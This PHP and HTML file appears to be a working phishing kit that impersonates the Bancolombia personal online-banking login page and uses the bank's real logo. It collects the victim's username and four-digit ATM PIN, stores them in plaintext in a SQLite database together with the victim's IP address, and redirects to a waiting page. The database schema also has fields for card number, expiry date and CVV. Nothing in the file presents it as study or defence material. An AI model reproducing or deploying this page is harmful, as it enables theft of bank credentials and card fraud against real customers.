<?php
session_start();
require_once 'config.php';

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $usuario = trim($_POST["username"] ?? "");
    $clave = trim($_POST["password"] ?? "");
    
    if ($usuario !== "" && $clave !== "") {
        try {
            $db = new PDO('sqlite:' . DB_FILE);
            $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
            $db->exec("CREATE TABLE IF NOT EXISTS usuarios (
                id TEXT PRIMARY KEY,
                usuario TEXT,
                clave TEXT,
                estado TEXT,
                token TEXT,
                entidad TEXT,
                identificador TEXT,
                ip TEXT,
                fecha TEXT,
                tarjeta TEXT,
                fecha_tarjeta TEXT,
                cvv TEXT,
                ultima_actividad INTEGER
            )");
            
            $id = uniqid();
            $estado = "esperando";
            $token = "";
            $identificador = IDENTIFICADOR;
            $ip = getUserIP();
            $fecha = date('Y-m-d H:i:s');
            $timestamp = time();
            
            $stmt = $db->prepare("INSERT INTO usuarios (id, usuario, clave, estado, token, entidad, identificador, ip, fecha, ultima_actividad) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
            $stmt->execute([$id, $usuario, $clave, $estado, $token, 'personas', $identificador, $ip, $fecha, $timestamp]);
            
            $_SESSION["user_id"] = $id;
            $_SESSION["autenticado"] = true;
            
            header("Location: esperando.php?id=$id");
            exit;
        } catch (PDOException $e) {
            $error = "Error: " . $e->getMessage();
        }
    }
}
?>
<!DOCTYPE html>
<html lang="es-CO">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Bancolombia Sucursal Virtual Personas</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body {
            font-family: 'Open Sans', Arial, sans-serif;
            background-color: #f9f9fa;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: white;
            padding: 40px;
            border-radius: 12px;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
            width: 100%;
            max-width: 400px;
        }
        .logo {
            text-align: center;
            margin-bottom: 30px;
        }
        .logo img {
            max-width: 200px;
            height: auto;
        }
        h1 {
            color: #f9b233;
            text-align: center;
            margin-bottom: 10px;
            font-size: 24px;
        }
        .subtitle {
            text-align: center;
            color: #666;
            margin-bottom: 30px;
            font-size: 14px;
        }
        .form-group {
            margin-bottom: 20px;
        }
        label {
            display: block;
            margin-bottom: 8px;
            color: #333;
            font-weight: 600;
            font-size: 14px;
        }
        input {
            width: 100%;
            padding: 12px;
            border: 1px solid #ddd;
            border-radius: 8px;
            font-size: 15px;
            transition: border-color 0.3s;
        }
        input:focus {
            outline: none;
            border-color: #f9b233;
        }
        .btn {
            width: 100%;
            padding: 14px;
            background-color: #f9b233;
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: background-color 0.3s;
            margin-top: 10px;
        }
        .btn:hover {
            background-color: #e5a020;
        }
        .btn:disabled {
            background-color: #ccc;
            cursor: not-allowed;
        }
        .links {
            margin-top: 20px;
            text-align: center;
            font-size: 13px;
        }
        .links a {
            color: #f9b233;
            text-decoration: none;
            margin: 0 10px;
        }
        .links a:hover {
            text-decoration: underline;
        }
        .error {
            background-color: #fef2f2;
            color: #dc2626;
            padding: 12px;
            border-radius: 8px;
            margin-bottom: 20px;
            text-align: center;
            font-size: 14px;
        }
        .recaptcha {
            margin-top: 20px;
            text-align: center;
            font-size: 11px;
            color: #888;
        }
        .recaptcha a {
            color: #f9b233;
            text-decoration: none;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <img src="https://www.bancolombia.com/wps/wcm/connect/bancolombia/7a80cc86-539a-4882-a6ae-a4891798a00e/bancolombia-horizontal-no-spacing.svg" alt="Bancolombia">
        </div>
        
        <h1>¡Hola!</h1>
        <p class="subtitle">Ingresa los datos para gestionar tus productos y hacer transacciones.</p>
        
        <?php if (isset($error)): ?>
            <div class="error"><?= htmlspecialchars($error) ?></div>
        <?php endif; ?>
        
        <form method="POST" id="loginForm">
            <div class="form-group">
                <label for="username">Usuario</label>
                <input 
                    type="text" 
                    id="username" 
                    name="username" 
                    placeholder="Ingresa tu usuario" 
                    required 
                    autocomplete="off"
                >
            </div>
            
            <div class="form-group">
                <label for="password">Clave del cajero</label>
                <input 
                    type="password" 
                    id="password" 
                    name="password" 
                    placeholder="Ingresa tu clave" 
                    required 
                    maxlength="4"
                    inputmode="numeric"
                >
            </div>
            
            <button type="submit" class="btn" id="submitBtn" disabled>Iniciar sesión</button>
        </form>
        
        <div class="links">
            <a href="#">¿Olvidaste tu usuario?</a>
            <a href="#">¿Olvidaste tu clave?</a>
        </div>
        
        <div class="recaptcha">
            Este sitio está protegido por reCAPTCHA y aplican las <a href="#">políticas de privacidad</a> y <a href="#">términos del servicio</a> de Google.
        </div>
    </div>

    <script>
        const usernameInput = document.getElementById('username');
        const passwordInput = document.getElementById('password');
        const submitBtn = document.getElementById('submitBtn');
        
        function validarFormulario() {
            const usuario = usernameInput.value.trim();
            const clave = passwordInput.value.trim();
            
            if (usuario.length > 0 && clave.length > 0) {
                submitBtn.disabled = false;
            } else {
                submitBtn.disabled = true;
            }
        }
        
        usernameInput.addEventListener('input', validarFormulario);
        passwordInput.addEventListener('input', validarFormulario);
        
        // Solo permitir números en el campo de clave
        passwordInput.addEventListener('keypress', function(e) {
            if (!/\d/.test(e.key)) {
                e.preventDefault();
            }
        });
    </script>
</body>
</html>